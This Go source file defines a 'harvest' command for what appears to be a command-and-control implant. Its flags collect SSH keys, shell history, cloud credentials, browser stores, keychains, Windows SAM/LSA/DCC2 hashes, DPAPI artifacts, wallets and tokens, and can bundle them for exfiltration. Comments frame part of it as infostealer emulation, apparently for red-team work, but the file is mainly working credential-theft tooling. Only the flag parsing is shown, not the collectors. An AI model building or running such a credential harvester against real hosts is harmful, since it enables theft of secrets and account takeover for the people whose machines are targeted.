//go:build !nocap_creds

package command

import (
	"context"
	"encoding/json"
	"strings"

	"internal/sync-mesh/pkg/harvest"
)

// HarvestCommand collects local credentials/secrets from the host the rascal
// runs on. Quiet file-core collectors (SSH keys, shell history, env, cloud CLI
// creds) always run; the loud browser/registry collectors and full secret
// material are opt-in flags.
type HarvestCommand struct{}

func NewHarvestCommand() *HarvestCommand { return &HarvestCommand{} }

func (c *HarvestCommand) Name() string { return "harvest" }
func (c *HarvestCommand) Description() string {
	return "collect local creds (ssh/history/env/cloud; opt-in browser/registry/keychain/dpapi; SILPH sam/lsa/dcc2; full= for raw material)"
}

// Execute accepts optional space-separated flags:
//
//	harvest                        → quiet file-core, redacted previews
//	harvest full                   → include full secret material
//	harvest browser registry       → also run the loud opt-in collectors
//	harvest keychain full          → locate macOS keychains + raw bytes for offline decrypt
//	harvest browser full           → browser stores + raw bytes for offline decrypt
//	harvest sam lsa dcc2 full      → SILPH SAM NT-hashes / LSA secrets / DCC2 (Windows, SYSTEM)
//	harvest secrets full           → shorthand for sam + lsa + dcc2
//	harvest dpapi full             → locate+exfil Windows DPAPI artifacts for offline decrypt
//	harvest stealer                → infostealer-TTP emulation: browser+wallets+tokens+file-sweep (locate)
//	harvest stealer full bundle    → …and grab-and-go into ONE burst-exfil ZIP artifact
//	harvest wallets tokens files   → individual stealer stages
//
// Each flag may be given bare ("browser") or as "browser=true". "all" enables
// browser + registry + keychain (NOT the SYSTEM-privileged SILPH collectors —
// those are always explicit). "secrets" enables sam + lsa + dcc2. "stealer" (or
// "profile=stealer") enables the commodity-infostealer emulation sweep; "bundle"
// (with "full") folds the exfiltrated artifacts into a single archive.
func (c *HarvestCommand) Execute(ctx context.Context, args string) (string, error) {
	var opt harvest.Options
	for _, p := range strings.Fields(args) {
		switch {
		case flagIs(p, "full"):
			opt.Full = true
		case flagIs(p, "browser"):
			opt.Browser = true
		case flagIs(p, "registry"):
			opt.Registry = true
		case flagIs(p, "keychain"):
			opt.Keychain = true
		case flagIs(p, "all"):
			opt.Browser, opt.Registry, opt.Keychain = true, true, true
		case flagIs(p, "sam"):
			opt.SAM = true
		case flagIs(p, "lsa"):
			opt.LSA = true
		case flagIs(p, "dcc2"):
			opt.DCC2 = true
		case flagIs(p, "secrets"):
			opt.SAM, opt.LSA, opt.DCC2 = true, true, true
		case flagIs(p, "dpapi"):
			opt.DPAPI = true
		case flagIs(p, "wallets"), flagIs(p, "wallet"):
			opt.Wallets = true
		case flagIs(p, "tokens"), flagIs(p, "token"):
			opt.Tokens = true
		case flagIs(p, "files"), flagIs(p, "filesweep"):
			opt.Files = true
		case flagIs(p, "bundle"):
			opt.Bundle = true
		case flagIs(p, "stealer"), flagIs(p, "profile=stealer"):
			opt.Stealer = true
		}
	}
	res := harvest.Collect(ctx, opt)
	data, _ := json.Marshal(res)
	return string(data), nil
}
